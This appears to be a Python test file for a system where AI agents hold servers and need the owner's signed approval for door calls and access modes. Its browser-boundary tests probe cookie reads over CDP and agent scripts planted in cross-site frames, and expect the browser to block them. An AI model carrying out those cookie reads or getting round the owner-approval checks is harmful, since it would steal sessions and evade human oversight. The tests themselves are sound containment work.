                                                    "what_to_do": "Answer yes", "door_call": call,
                                                    "options": ["Yes, run it once", "No"]}).split("N-")[1].split(".")[0])
        yes = json.dumps({"v": 1, "kind": "door-call", "fleet": self.fleet, "need": nid, "call": call,
                          "at": round(hub.now())},
                         sort_keys=True, separators=(",", ":"))

        def answer(signature, db="test-generation"):
            return self.call(f"/ui/needs/{nid}", {"request_id": str(uuid.uuid4()), "db": db,
                                                  "choice": 0, "statement": yes, "signature": signature},
                             source=PHONE, token=got["key"])
        status, said = answer(owner_sign(yes, secret))
        self.assertEqual(status, 409, said)                             # the Mac has not certified the key yet
        self.assertIn("owner key on the Mac", said["error"])
        self.assertEqual(self.certify(self.certificate(key=key))[0], 200)
        self.assertEqual(answer(owner_sign(yes))[0], 409)               # another key signed it
        self.assertIsNone(hub.q1("SELECT answer FROM needs WHERE id=?", (nid,))["answer"])
        import vault
        ran = []

        def openssl(said):                              # this machine's OpenSSL, the second check
            def takes(point, message, signature):
                ran.append(hub.LOCK._is_owned())
                return said
            return patch.object(vault, "openssl_takes", takes)
        with openssl(False):                            # OpenSSL refuses what our ECDSA takes
            self.assertEqual(answer(owner_sign(yes, secret))[0], 409)
        with openssl(None):                             # OpenSSL could not be asked this time
            status, said = answer(owner_sign(yes, secret))
        self.assertEqual((status, said.get("code")), (503, "signature_unchecked"), said)
        self.assertEqual(ran, [False, False])           # each check ran once, and before the hub's lock
        self.assertIsNone(hub.q1("SELECT answer FROM needs WHERE id=?", (nid,))["answer"])
        good = owner_sign(yes, secret)                  # kept as True before the lock, which then finds another hub
        with openssl(True):
            self.assertEqual(answer(good, db="another-generation")[0], 409)
        row = hub.q1("SELECT key, statement FROM owner_device_signing")
        for column, value in (("statement", None), ("key", owner_point(secret + 1))):  # no certificate, a new key
            hub.q(f"UPDATE owner_device_signing SET {column}=?", (value,))
            self.assertEqual(answer(good)[0], 409, column)
            hub.q(f"UPDATE owner_device_signing SET {column}=?", (row[column],))
        real = hub.owner_device_at                      # the owner removes the phone between the check and the lock
        with patch.object(hub, "owner_device_at", lambda address: None if hub.LOCK._is_owned() else real(address)):
            status, said = answer(owner_sign(yes, secret))
        self.assertEqual((status, said.get("code")), (403, "not_owner_device"), said)  # what it sent changes nothing
        self.assertIsNone(hub.q1("SELECT answer FROM needs WHERE id=?", (nid,))["answer"])
        status, said = answer(owner_sign(yes, secret))
        self.assertEqual(status, 200, said)
        self.assertIsNotNone(hub.q1("SELECT approval FROM needs WHERE id=?", (nid,))["approval"])

    def test_a_phone_never_sets_full_access(self):
        """Whether the phone sets a server's mode is the owner's decision 3, which is open: the phone's certified key
        signs a yes to a door call, and no Full access. Its answer gets the 409 of an unsigned answer, and the item
        stays open."""
        from test_vault_central import owner_point, owner_sign
        secret = 0x2D0C0FFEE0B1A5ED5EED0F7E57C0DE0123456789ABCDEF0123456789ABCDEF02
        status, made = self.code()
        self.assertEqual(status, 200, made)
        status, got = self.call("/ui/owner/enroll", {"code": made["code"], "signing_key": owner_point(secret),
                                                     "binding": self.BINDING}, source=PHONE)
        self.assertEqual(status, 200, got)
        self.assertEqual(self.certify(self.certificate(key=owner_point(secret)))[0], 200)
        hub.TEAM["agents"]["ops"] = {"role": "worker", "runtime": "claude", "machine": "hub", "can": [],
                                     "servers": {"web-1": "fix"}}         # the agent that holds web-1 at Fix
        nid = int(hub.t_raise_needs_you("manager", run_card()).split("N-")[1].split(".")[0])
        mode = json.dumps({"v": 1, "kind": "door-mode", "fleet": self.fleet, "host": "web-1", "mode": "full",
                           "at": 1}, sort_keys=True, separators=(",", ":"))
        mode_now = mode.replace('"at":1', f'"at":{round(hub.now())}')
        for statement in (mode, None):
            body = {"request_id": str(uuid.uuid4()), "db": "test-generation", "choice": 1}
            if statement:
                body.update(statement=statement, signature=owner_sign(statement, secret))
            status, said = self.call(f"/ui/needs/{nid}", body, source=PHONE, token=got["key"])
            self.assertEqual(status, 409, said)
            self.assertIn("owner key on the Mac", said["error"])
        self.assertIsNone(hub.q1("SELECT answer FROM needs WHERE id=?", (nid,))["answer"])
        # nor from the server's own row (owner feature door_mode_set), Auto as little as Full access: the route is
        # none of a device's, and it refuses a device's address by itself too
        for mode in ("full", "auto"):
            statement = mode_now.replace('"full"', f'"{mode}"')
            status, said = self.call("/ui/door/mode", {"request_id": str(uuid.uuid4()), "db": "test-generation",
                                                       "host": "web-1", "statement": statement,
                                                       "signature": owner_sign(statement, secret)},
                                     source=PHONE, token=got["key"])
            self.assertEqual((status, said.get("auth")), (403, "device_not_allowed"), said)
        self.assertEqual(hub.door_modes_held(), {})

    def test_an_item_with_a_door_call_names_the_fleet_for_a_phones_statement(self):
        nid = int(hub.t_raise_needs_you("manager", {"title": "Start the runner", "why": "It adds cost",
                                                    "what_to_do": "Answer yes", "door_call": refusal("c" * 64),
                                                    "options": ["Yes, run it once", "No"]}).split("N-")[1].split(".")[0])
        item = hub.need_view(hub.q1("SELECT * FROM needs WHERE id=?", (nid,)))
        self.assertEqual(item["door_fleet"], self.fleet)
        plain = hub.t_raise_needs_you("manager", {"title": "Which name", "why": "The owner names it",
                                                  "what_to_do": "Answer with a name", "reason": "person"})
        item = hub.need_view(hub.q1("SELECT * FROM needs WHERE id=?", (int(plain.split("N-")[1].split(".")[0]),)))
        self.assertIsNone(item["door_fleet"])


    def test_a_phone_never_sets_a_server_back_to_auto(self):
        """The Auto card's first answer is the owner key's signature on the Mac, as Full access is: the phone's own
        certified key signs no mode. Keep Full access signs nothing, and a phone may press it."""
        from test_vault_central import owner_point, owner_sign
        secret = 0x3D0C0FFEE0B1A5ED5EED0F7E57C0DE0123456789ABCDEF0123456789ABCDEF03
        status, made = self.code()
        self.assertEqual(status, 200, made)
        status, got = self.call("/ui/owner/enroll", {"code": made["code"], "signing_key": owner_point(secret),
                                                     "binding": self.BINDING}, source=PHONE)
        self.assertEqual(status, 200, got)
        self.assertEqual(self.certify(self.certificate(key=owner_point(secret)))[0], 200)
        hub.TEAM["agents"]["ops"] = {"role": "worker", "runtime": "claude", "machine": "hub", "can": [],
                                     "servers": {"web-1": "fix"}}
        t = round(hub.now())
        hub.kv_set("door_modes_said", json.dumps({"at": t, "modes": {"web-1": {"mode": "full", "at": t - 100}}}))
        status, body = self.call("/ui/state?head=1", headers={"X-Fleet-Draws": "door_auto"})
        self.assertEqual(status, 200, body)

        def raise_auto():
            return int(hub.t_raise_needs_you("manager", {"title": "Anything", "why": "The work is done.",
                                                         "what_to_do": "Anything", "door_auto": "web-1"}
                                             ).split("N-")[1].split(".")[0])
        nid = raise_auto()
        auto = json.dumps({"v": 1, "kind": "door-mode", "fleet": self.fleet, "host": "web-1", "mode": "auto",
                           "at": t}, sort_keys=True, separators=(",", ":"))
        for statement in (auto, None):
            body = {"request_id": str(uuid.uuid4()), "db": "test-generation", "choice": 0}
            if statement:
                body.update(statement=statement, signature=owner_sign(statement, secret))
            status, said = self.call(f"/ui/needs/{nid}", body, source=PHONE, token=got["key"])
            self.assertEqual(status, 409, said)
            self.assertIn("owner key on the Mac", said["error"])
        self.assertIsNone(hub.q1("SELECT answer FROM needs WHERE id=?", (nid,))["answer"])
        self.assertEqual(hub.door_modes_held(), {})
        status, said = self.call(f"/ui/needs/{nid}", {"request_id": str(uuid.uuid4()), "db": "test-generation",
                                                      "choice": 1}, source=PHONE, token=got["key"])
        self.assertEqual(status, 200, said)


class PhoneRecoveryCopy(Devices):
    """DevOps plan V12 (the coordinator, 6 November 2026): the recovery code gets a copy off the owner's Mac with no
    step of his. A newer phone sends a second key of its own with its enrollment, bound to the same one-time value of
    the Mac's QR; the Mac seals the code to it; the hub carries only the sealed box, until that phone says that it
    holds the code; then the hub keeps only that time. Nothing of it is on his screen."""

    KEY = base64.b64encode(b"\x04" + b"\x11" * 64).decode()
    BINDING = base64.b64encode(b"\x22" * 32).decode()
    RECOVERY = base64.b64encode(b"\x04" + b"\x55" * 64).decode()
    SEALED = base64.b64encode(b"\x04" + b"\x66" * 64 + b"\x77" * 12 + b"\x88" * 42).decode()

    def enroll_with(self, **more):
        status, made = self.code()
        self.assertEqual(status, 200, made)
        return self.call("/ui/owner/enroll", dict({"code": made["code"], "signing_key": self.KEY,
                                                   "binding": self.BINDING}, **more), source=PHONE)

    def phone(self):
        return next(d for d in self.call("/ui/owner/devices")[1]["devices"] if d["device"] == "iphone")

    def box(self, sealed=None, source=None):
        body = {"request_id": str(uuid.uuid4()), "db": "test-generation", "sealed": sealed or self.SEALED}
        return self.call("/ui/owner/devices/iphone/recovery", body, **({"source": source} if source else {}))

    def test_the_phone_takes_its_copy_once_and_the_hub_keeps_only_the_time(self):
        """The phone opens its sealed box once and the hub keeps only the time: no receipt keeps the box either, also
        none that a hub of before 5 December 2026 wrote. A late POST of the box that the phone
        opened never deletes a box that the Mac sealed after it (owner API 1.436), and a phone of before keeps its
        receipt's body, so its repeat after the release gets its first answer."""
        for wrong in ({"recovery_key": self.KEY, "recovery_binding": self.BINDING},       # the signing key again
                      {"recovery_key": "AAAA", "recovery_binding": self.BINDING},
                      {"recovery_key": self.RECOVERY}):
            status, answer = self.enroll_with(**wrong)
            self.assertEqual(status, 400, answer)
        status, got = self.enroll_with(recovery_key=self.RECOVERY, recovery_binding=self.BINDING)
        self.assertEqual(status, 200, got)
        phone = self.phone()
        self.assertEqual((phone["recovery_key"], phone["recovery_binding"], phone["recovery"]),
                         (self.RECOVERY, self.BINDING, None))
        self.assertEqual(self.box(source=PHONE)[0], 403)                 # a phone never writes its own box
        self.assertEqual(self.box(sealed="AAAA")[0], 400)
        status, answer = self.box()
        self.assertEqual((status, answer.get("sealed")), (200, True), answer)
        self.assertEqual(self.phone()["recovery"], {"sealed": True, "held": None})
        self.assertEqual(self.call("/ui/owner/devices/iphone/recovery?db=test-generation")[0], 403)   # not the Mac
        status, answer = self.call("/ui/owner/devices/iphone/recovery?db=test-generation", token=got["key"],
                                   source=PHONE)
        self.assertEqual((status, answer["sealed"]), (200, self.SEALED), answer)
        held = {"request_id": str(uuid.uuid4()), "db": "test-generation"}
        self.assertEqual(self.call("/ui/owner/devices/iphone/recovery/held", held)[0], 403)   # from the phone alone

        def tell(box=None, **more):
            """The phone's POST that it holds the code, of the box that it opened (owner API 1.436), or of none."""
            digest = {} if box is None else {"sealed_sha256": hashlib.sha256(box.encode()).hexdigest()}
            return self.call("/ui/owner/devices/iphone/recovery/held", dict(
                held, request_id=str(uuid.uuid4()), **digest, **more), token=got["key"], source=PHONE)

        # The Mac seals again before a POST of the old box comes: it deletes nothing, and the phone reads the new box
        # (with no digest it deletes the new box, which no phone opened, and the hub says held)
        newer = base64.b64encode(b"\x04" + b"\x67" * 64 + b"\x77" * 12 + b"\x88" * 42).decode()
        self.assertEqual(self.box(sealed=newer)[0], 200)
        status, answer = tell(self.SEALED)
        self.assertEqual((status, answer.get("sealed"), answer.get("code")), (409, True, None), answer)
        self.assertEqual(hub.q1("SELECT sealed FROM owner_device_recovery WHERE device='iphone'")["sealed"], newer)
        self.assertEqual(self.phone()["recovery"], {"sealed": True, "held": None})     # the Mac sees no copy held
        for wrong in ("AB" * 32, "ab" * 31, None, 7):           # null would delete whatever box the hub holds
            self.assertEqual(tell(sealed_sha256=wrong)[0], 400, wrong)
        self.assertEqual(hub.q1("SELECT sealed FROM owner_device_recovery WHERE device='iphone'")["sealed"], newer)
        self.assertEqual(self.call("/ui/owner/devices/iphone/recovery?db=test-generation", token=got["key"],
                                   source=PHONE)[1]["sealed"], newer)
        status, answer = tell(newer)
        self.assertEqual((status, answer.get("held")), (200, True), answer)
        first = self.phone()["recovery"]
        status, answer = tell(newer)                                    # no box any more
        self.assertEqual((status, answer.get("sealed"), answer.get("code")), (409, False, None), answer)
        self.assertEqual(self.phone()["recovery"], first)               # and the time of the hold stays
        self.assertEqual(self.box()[0], 200)                            # a phone of before names no box, as before
        before = str(uuid.uuid4())
        status, answer = self.call("/ui/owner/devices/iphone/recovery/held", dict(held, request_id=before),
                                   token=got["key"], source=PHONE)
        self.assertEqual((status, answer.get("held")), (200, True), answer)
        self.assertEqual(hub.q1("SELECT body FROM ui_controls WHERE request_id=?", (before,))["body"],
                         json.dumps({"device": "iphone"}))             # its receipt's body of before 1.436
        copy = self.phone()["recovery"]
        self.assertEqual(copy["sealed"], False)
        self.assertIsNotNone(copy["held"])
        self.assertIsNone(self.call("/ui/owner/devices/iphone/recovery?db=test-generation", token=got["key"],
                                    source=PHONE)[1]["sealed"])
        self.assertEqual(hub.q1("SELECT sealed FROM owner_device_recovery WHERE device='iphone'")["sealed"], None)
        again = self.call("/ui/owner/devices/iphone/recovery/held", dict(held, request_id=str(uuid.uuid4())),
                          token=got["key"], source=PHONE)
        self.assertEqual((again[0], again[1].get("sealed")), (409, False), again)
        hub.q("INSERT INTO ui_controls(request_id,route,body,client,created,result) VALUES('old',?,?,'mac',1,'{}')",
              ("owner/devices/iphone/recovery", json.dumps({"sealed": self.SEALED})))
        self.assertEqual(hub.migrate(), [])
        self.assertFalse([r["route"] for r in hub.q("SELECT route, body, result FROM ui_controls")
                          if self.SEALED in r["body"] + r["result"] or newer in r["body"] + r["result"]])
        status, got = self.enroll_with()                                   # an older build: no recovery key
        self.assertEqual(status, 200, got)
        self.assertEqual((self.phone()["recovery_key"], self.phone()["recovery"]), (None, None))
        self.assertEqual(self.box()[0], 404)

    def test_an_item_that_opens_the_add_device_picture(self):
        options = ["Show the picture", "Not now"]
        base = {"title": "Your phone enrolls again", "why": "Its copy of the recovery code needs it.",
                "what_to_do": "Press Show the picture on your Mac, and scan it with your phone."}
        for wrong in ({"add_device": True}, {"add_device": "yes", "options": options},
                      {"add_device": True, "options": options, "door_call": "c" * 64}):
            with self.assertRaises(hub.ToolError):
                hub.t_raise_needs_you("manager", dict(base, **wrong))
        said = hub.t_raise_needs_you("manager", dict(base, add_device=True, options=options))
        self.assertIn("opens the Add device picture", said)
        need = hub.q1("SELECT * FROM needs ORDER BY id DESC LIMIT 1")
        self.assertEqual(hub.need_view(need)["add_device"], 1)


class AppServers(Access):
    """Servers for apps (UI-API.md 1.122, the owner's yes of 11 November 2026 to "Server access from the app alone"):
    the door may run on the hub's server, the manager may hold a business's servers, a holder's server takes no
    second agent, /ui/servers lists the servers for apps, and a server that the owner added is no canary."""

    def told(self, words):
        return [r["text"] for r in hub.q("SELECT text FROM events WHERE agent='manager' AND text LIKE ?",
                                         (f"%{words}%",))]

    def test_the_door_may_run_on_the_hub_s_server_and_on_no_other_machine_of_the_fleet(self):
        team = self.origin_team()
        team["door"] = {"address": team["addresses"]["hub"], "port": 8766}
        hub.validate_door(team)
        team["door"]["address"] = team["addresses"]["vps"]
        with self.assertRaisesRegex(ValueError, "on a server of its own or on the hub's server, and on no other "
                                                "machine of the fleet"):
            hub.validate_door(team)

    def test_the_manager_holds_a_server_and_its_start_text_names_it(self):
        status, receipt = self.grant(agent="manager", server="web-1", level="fix")
        self.assertEqual((status, receipt["level"], receipt["mode"]), (200, "fix", "fix"), receipt)
        self.assertEqual(self.origin_team()["agents"]["manager"]["servers"], {"web-1": "fix"})
        self.assertEqual(hub.fix_holders(hub.TEAM, "web-1"), ["manager"])
        self.assertIn("`ops <server> <action>`", " ".join(hub.holdings_parts("manager")))
        self.assertIn("web-1 (fix)", " ".join(hub.holdings_parts("manager")))

    def test_an_agent_that_shares_its_server_gets_no_server_through_the_door(self):
        """The reverse of the rule below: the door knows a caller by its server's address alone, so the agent beside
        a holder on one server would be the holder to the door. The grant is refused while the agent shares its
        server; taking a holding back is never refused."""
        team = self.origin_team()
        team["agents"]["lead"]["machine"] = "vps"                   # a second agent on the server of vps
        team["agents"]["vps"]["servers"] = {"web-9": "read"}        # a holding from before the rule
        self.write_team(team)
        status, answer = self.grant(level="fix")
        self.assertEqual(status, 409, answer)
        self.assertIn("the door knows a caller by its server's address", answer["error"])
        self.assertNotIn("web-1", self.origin_team()["agents"]["vps"]["servers"])
        status, receipt = self.grant(server="web-9", level=None)
        self.assertEqual((status, receipt.get("changed")), (200, True), receipt)

    def test_a_holder_s_server_takes_no_second_agent(self):
        self.joined("box", "linux", source=OTHER, user="fleet")
        team = self.origin_team()
        team["agents"]["scout"] = {"role": "worker", "runtime": "codex", "machine": "box", "can": ["shell"],
                                   "servers": {"web-1": "fix"}}
        self.write_team(team)
        # a server service that gives a second agent its key, so that only the door's rule can refuse one
        self.assertEqual(self.reading("box", source=OTHER, os_name="Ubuntu 24.04.1 LTS",
                                      features=[hub.INSTALL_KEY])[0], 200)
        view, servers = self.servers()
        self.assertIn("door_caller", servers["box"]["why"])
        self.assertNotIn("door_caller", servers["vps"]["why"])
        status, answer = self.add_agent("box", "second", "codex")
        self.assertEqual(status, 409, answer)
        self.assertIn("holds servers through the door and runs alone on box", answer["error"])

    def test_the_servers_for_apps_are_listed_with_their_holders_and_the_door_s_word(self):
        self.grant(agent="manager", server="web-1", level="fix")
        self.grant(agent="vps", server="mac-studio", level="fix")       # a machine of the fleet: not for apps
        self.assertEqual(self.owner("/ui/door/host", host="shop-1", state="installed", said="", added=True)[0], 200)
        view, servers = self.servers()
        apps = {a["name"]: a for a in view["apps"]}
        self.assertEqual(sorted(apps), ["shop-1", "web-1"])
        self.assertNotIn("web-1", servers)
        self.assertEqual(apps["web-1"]["holders"], [{"agent": "manager", "level": "fix"}])
        self.assertIsNone(apps["web-1"]["door"])
        self.assertEqual(apps["shop-1"]["holders"], [])
        self.assertEqual({k: apps["shop-1"]["door"][k] for k in ("state", "added")}, {"state": "installed", "added": True})
        # Remove server: the app took the door's parts off, so the server leaves the list
        status, got = self.owner("/ui/door/host", host="shop-1", state="removed", said="")
        self.assertEqual((status, got["changed"]), (200, True), got)
        self.assertEqual([a["name"] for a in self.servers()[0]["apps"]], ["web-1"])
        self.assertEqual(self.owner("/ui/door/host", host="shop-1", state="removed", said="")[1]["changed"], False)
        self.assertEqual(self.owner("/ui/door/host", host="shop-1", state="passed", said="", added="yes")[0], 400)

    def test_a_server_that_the_owner_added_is_no_canary(self):
        self.grant(agent="manager", server="shop-1", level="fix")
        for state in ("installed", "passed"):
            status, got = self.owner("/ui/door/host", host="shop-1", state=state, said="", added=True)
            self.assertEqual((status, got["changed"]), (200, True), got)
        self.assertEqual(self.told("call door_rollout"), [])
        self.assertIsNone(hub.door_waits_after())
        self.assertIn("Manager holds it through the door: `ops shop-1 help` lists its forms.",
                      self.told("The owner added shop-1 for apps")[-1])
        self.owner("/ui/door/host", host="shop-2", state="failed", said="ubuntu 22.04 is not covered", added=True)
        self.assertEqual(self.told("the parts on no other server"), [])
        self.assertIn("ubuntu 22.04 is not covered", self.told("which the owner added for apps")[-1])
        # a server that the app finds by its tags is still the canary
        self.owner("/ui/door/host", host="ci-1", state="passed", said="")
        self.assertEqual(hub.door_waits_after(), "ci-1")
        self.assertEqual(len(self.told("call door_rollout with go true")), 1)


@unittest.skipUnless(sys.platform == "linux" and os.environ.get("FLEET_R05_CONTAINER") == "1",
                     "requires a disposable privileged Linux container (set FLEET_R05_CONTAINER=1)")
class BrowserBoundary(unittest.TestCase):
    def test_browser_and_vault_as_separate_linux_users(self):
        """Real bind, connect, VNC handshake, profile permissions, filtered CDP and a two-step login.
        FLEET_R05_CONTAINER=1 python3 -m unittest test_server_access.BrowserBoundary"""
        import fleet
        from release_server import vendor_programs
        from leftovers import ROOT, TEST_DIR
        tag = "fleet-r05-test-" + uuid.uuid4().hex[:12]
        package = fleet.BROWSER_MCP_PACKAGE
        image = f"""FROM node:{vendor_programs.NODE_VERSION}-bookworm-slim
RUN apt-get update -q && apt-get install -y --no-install-recommends \
    python3 nftables chromium chromium-sandbox xvfb xauth x11vnc openbox fonts-liberation util-linux passwd systemd sudo && \
    rm -rf /var/lib/apt/lists/*
ENV NPM_CONFIG_MIN_RELEASE_AGE=7 NPM_CONFIG_IGNORE_SCRIPTS=true PLAYWRIGHT_SKIP_BROWSER_DOWNLOAD=1 PUPPETEER_SKIP_DOWNLOAD=true
RUN npm install --prefix /opt/r05 --ignore-scripts --min-release-age=7 --before={package['as_of']} \
    --no-audit --no-fund {package['name']}@{package['version']} playwright-core@1.61.0
"""
        container = tag + "-run"
        subprocess.run(["docker", "build", "-q", "-t", tag, "-"], text=True, input=image, check=True, timeout=1200)
        try:
            tests = os.path.normpath("/kit/" + os.path.relpath(TEST_DIR, ROOT))
            subprocess.run(["docker", "run", "--rm", "--name", container, "--privileged", "--cgroupns=private",
                            "--network=none", "--shm-size=256m", "--tmpfs", "/run", "-v", f"{ROOT}:/kit:ro",
                            "-w", "/kit", "-e", f"PYTHONPATH=/kit:{tests}", "-e", "PYTHONDONTWRITEBYTECODE=1",
                            "-e", "FLEET_R05_INSIDE=1", tag, "python3", tests + "/test_server_access.py",
                            "browser-boundary"], check=True, timeout=240)
        finally:
            subprocess.run(["docker", "rm", "-f", container], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=30)
            subprocess.run(["docker", "rmi", tag], check=True, timeout=60)


def boundary_broker():
    """Run the actual socket broker. Supply the test site's login only to its private store fixture."""
    import vault
    conf = {"socket": "/run/fleet-vault/vault.sock", "store": "/var/lib/fleet-vault/store", "worker_group": "fleet-agents"}
    login = input()
    item_id = "00000000-0000-4000-8000-000000000005"

    def store_item(key):
        assert key == item_id
        return {"key": "test", "value": login}

    def test_hub(caller, method, path, body):
        assert method == "POST" and body["job"] == 1
        assert (caller["caller_user"], caller["agent"], caller["agent_key"]) == ("fleet-alpha", "alpha", "A" * 43)
        if path == "/helper/vault/alpha":
            assert body["kind"] == "signin"
            return 200, {"ok": True, "job": 1, "login": "bws://" + item_id,
                         "fingerprint_salts": {"password": "a" * 32, "totp": "b" * 32}}
        if path == "/helper/vault/alpha/fingerprints":
            assert {item["kind"] for item in body["fingerprints"]} == {"password", "totp"}
            return 200, {"ok": True, "job": 1, "stored": len(body["fingerprints"]), "known": 0}
        assert path == "/helper/vault/alpha/signed" and body["origins"]
        return 200, {"ok": True, "job": 1}

    with patch.object(vault, "LocalStore") as store, patch.object(vault, "hub", test_hub):
        store.return_value.item.side_effect = store_item
        with contextlib.closing(vault.Broker(conf).open()) as broker:
            threading.Thread(target=broker.serve, daemon=True).start()
            print("ready", flush=True)
            sys.stdin.read()  # The test supervisor closes this pipe to stop the service.


def boundary_clients(url):
    """Run both installed automation clients as the ordinary agent, against the offline fixture."""
    import fleet
    tool = fleet.browser_tool(9300)
    binary = "/opt/r05/node_modules/.bin/" + tool["package"]["bin"]
    installed = {"program": [shutil.which("node"), binary], "path": os.environ["PATH"]}
    with patch.object(fleet, "package_ready", return_value=installed):
        command, args = fleet.program_start(tool)
    with subprocess.Popen([command, *args], env=dict(os.environ, **tool["settings"]),
                          stdin=subprocess.PIPE, stdout=subprocess.PIPE, text=True) as server:
        def send(**message):
            server.stdin.write(json.dumps({"jsonrpc": "2.0", **message}) + "\n")
            server.stdin.flush()

        def request(number, method, params):
            send(id=number, method=method, params=params)
            for line in server.stdout:
                reply = json.loads(line)
                if reply.get("id") == number:
                    assert "result" in reply, reply
                    result = reply["result"]
                    assert not result.get("isError"), result
                    return result
            raise AssertionError(f"browser MCP ended during {method}")

        def call(number, name, **arguments):
            result = request(number, "tools/call", {"name": name, "arguments": arguments})
            return "\n".join(part["text"] for part in result["content"] if part["type"] == "text")

        watchdog = threading.Timer(35, server.kill)
        watchdog.start()
        try:
            request(1, "initialize", {"protocolVersion": "2025-03-26", "capabilities": {},
                                      "clientInfo": {"name": "browser-test", "version": "1"}})
            send(method="notifications/initialized")
            assert "about:blank" in call(2, "list_pages")
            listed = call(3, "new_page", url=url)
            page = int(re.search(r"(?m)^(\d+): .*\[selected\]", listed)[1])
            snapshot = call(4, "take_snapshot", pageId=page)
            assert "button" in snapshot and "Go" in snapshot, snapshot
            boundary_probe("signin", url.removesuffix("/login"))
            snapshot = call(5, "take_snapshot", pageId=page)
            field = re.search(r'uid=(\S+) textbox "Note"', snapshot)[1]
            button = re.search(r'uid=(\S+) button "Save"', snapshot)[1]
            call(6, "fill", pageId=page, uid=field, value="signed action")
            call(7, "click", pageId=page, uid=button)
            assert "Saved" in call(8, "wait_for", pageId=page, text=["Saved"], timeout=5000)
            shot = request(9, "tools/call", {"name": "take_screenshot", "arguments": {"pageId": page}})
            assert any(item.get("type") == "image" and item.get("data") for item in shot["content"])
        finally:
            watchdog.cancel()
            server.kill()

    script = """
const {chromium} = require('/opt/r05/node_modules/playwright-core');
(async () => {
    const browser = await chromium.connectOverCDP(process.argv[1], {noDefaults: true, timeout: 10000});
    const page = await browser.contexts()[0].newPage();
    await page.goto(process.argv[2].replace("127.0.0.1","localhost"), {waitUntil: 'domcontentloaded', timeout: 10000});
    if (await page.getByRole('button', {name: 'Go'}).count() !== 1)
        throw Error('Playwright did not see the local form');
    await page.goto(new URL('/edit', process.argv[2]).href);
    await page.getByRole('textbox', {name: 'Note'}).fill('signed Playwright action');
    await page.getByRole('button', {name: 'Save'}).click();
    await page.getByText('Saved').waitFor({state: 'visible', timeout: 5000});
    const client = await page.context().newCDPSession(page);
    for (const [method, params] of [['Network.getAllCookies', {}], ['Runtime.evaluate', {expression:'document.cookie'}]]) {
        try {
            await client.send(method, params);
            throw Error('unexpected success: ' + method);
        } catch (error) {
            if (!String(error).includes('CDP_METHOD_BLOCKED')) throw error;
        }
    }
    await client.detach();
    await page.close();
    await browser.close();
})().catch(err => { console.error(err); process.exit(1); });
"""
    endpoint = "ws+unix://" + fleet.browser_socket_path() + ":/devtools/browser/fleet"
    subprocess.run(["node", "-e", script, endpoint, url], check=True, timeout=25)


def boundary_probe(kind, value):
    import fleet
    if kind == "clients":
        return boundary_clients(value)
    if kind == "signin":
        answer = fleet.vault_call({"op": "signin", "job": 1, "agent": "alpha", "agent_key": "A" * 43})
        assert answer == {"ok": True, "v": 2, "origin": value, "label": "test", "job": 1, "authenticator": True}
        return
    if kind in ("hold", "resume", "signed"):
        with fleet.Cdp(9300, timeout=5) as cdp:
            assert cdp.call("Browser.getVersion").get("product")

            def blocked(method, session=None, params=None):
                message = {"id": 100, "method": method, "params": params or {}}
                expected = {"id": 100, "error": {"code": -32000, "message": "CDP_METHOD_BLOCKED"}}
                if session is not None:
                    message["sessionId"] = expected["sessionId"] = session
                cdp.send(message)
                end = time.monotonic() + 5
                while True:
                    answer = cdp.message(end)
                    if answer.get("id") == 100:
                        assert answer == expected
                        return

            blocked("Network.getAllCookies")
            if kind == "hold":
                value, other, framed = value.split()
                # A page of another origin where the agent's script leaves a marker that a timer keeps setting: a
                # listener of the agent would run on in it the same way. The viewer must get a new document there.
                scripted = cdp.call("Target.createTarget", {"url": other, "background": True})["targetId"]
                end = time.monotonic() + 5
                while not any(t["targetId"] == scripted and t["url"] == other for t in cdp.call("Target.getTargets")["targetInfos"]):
                    assert time.monotonic() < end, "the scripted page did not open"
                    time.sleep(0.1)
                marking = cdp.call("Target.attachToTarget", {"targetId": scripted, "flatten": True})["sessionId"]
                marker = "const mark=()=>document.documentElement.dataset.r05='agent'; setInterval(mark, 25); mark()"
                assert cdp.call("Runtime.evaluate", {"expression": marker}, marking)["result"]["value"] == "agent"
                # Chrome's site isolation runs a frame of another site in an `iframe` target of its own, which the
                # frame tree of its page does not show: a marker of the agent in such a frame must go too.
                framing = cdp.call("Target.createTarget", {"url": framed, "background": True})["targetId"]
                end = time.monotonic() + 5
                while not any(t["targetId"] == framing and t["url"] == framed for t in cdp.call("Target.getTargets")["targetInfos"]):
                    assert time.monotonic() < end, "the framing page did not open"
                    time.sleep(0.1)
                page = cdp.call("Target.attachToTarget", {"targetId": framing, "flatten": True})["sessionId"]
                planted = None
                while planted != "agent":
                    assert time.monotonic() < end, "the agent's script did not run in the frame of another site"
                    time.sleep(0.1)
                    document = cdp.call("DOM.getDocument", {}, page)["root"]["nodeId"]
                    owner = cdp.call("DOM.querySelector", {"nodeId": document, "selector": "iframe"}, page)["nodeId"]
                    frame = owner and cdp.call("DOM.describeNode", {"nodeId": owner}, page)["node"].get("frameId")
                    with contextlib.suppress(fleet.CdpError):   # until its document of the other site is there
                        inner = cdp.call("Target.attachToTarget", {"targetId": frame, "flatten": True})["sessionId"]
                        planted = cdp.call("Runtime.evaluate", {"expression": marker}, inner)["result"].get("value")
                target = cdp.call("Target.createTarget", {"url": value})["targetId"]
                end = time.monotonic() + 5
                while not any(t["targetId"] == target and t["url"] == value for t in cdp.call("Target.getTargets")["targetInfos"]):
                    assert time.monotonic() < end, "the challenge page did not open"
                    time.sleep(0.1)
                session = cdp.call("Target.attachToTarget", {"targetId": target, "flatten": True})["sessionId"]
                cdp.call("Target.activateTarget", {"targetId": target})
                while True:
                    document = cdp.call("DOM.getDocument", {}, session)["root"]["nodeId"]
                    field = cdp.call("DOM.querySelector", {"nodeId": document, "selector": "#challenge"}, session)["nodeId"]
                    if field:
                        break
                    assert time.monotonic() < end, "the challenge field did not appear"
                    time.sleep(0.1)
                cdp.call("DOM.focus", {"nodeId": field}, session)
                cdp.call("Input.insertText", {"text": "a"}, session)
                print(target, scripted, framing, flush=True)
                assert input() == "check"
                try:
                    cdp.call("Runtime.evaluate", {"expression": "1+1"}, session)
                except (OSError, fleet.CdpLost):
                    pass
                else:
                    raise AssertionError("an old agent channel still worked during take-over")
                try:
                    with fleet.Cdp(9300, timeout=3) as other:
                        other.call("Browser.getVersion")
                except (OSError, ValueError, fleet.CdpError):
                    pass
                else:
                    raise AssertionError("a new agent channel opened during take-over")
            elif kind == "resume":
                value, frame = value.split()
                # a frame of another site in the tab that the owner had: no script of the agent reads what was typed
                inner = cdp.call("Target.attachToTarget", {"targetId": frame, "flatten": True})["sessionId"]
                blocked("Runtime.evaluate", inner, {"expression": "document.body.textContent"})
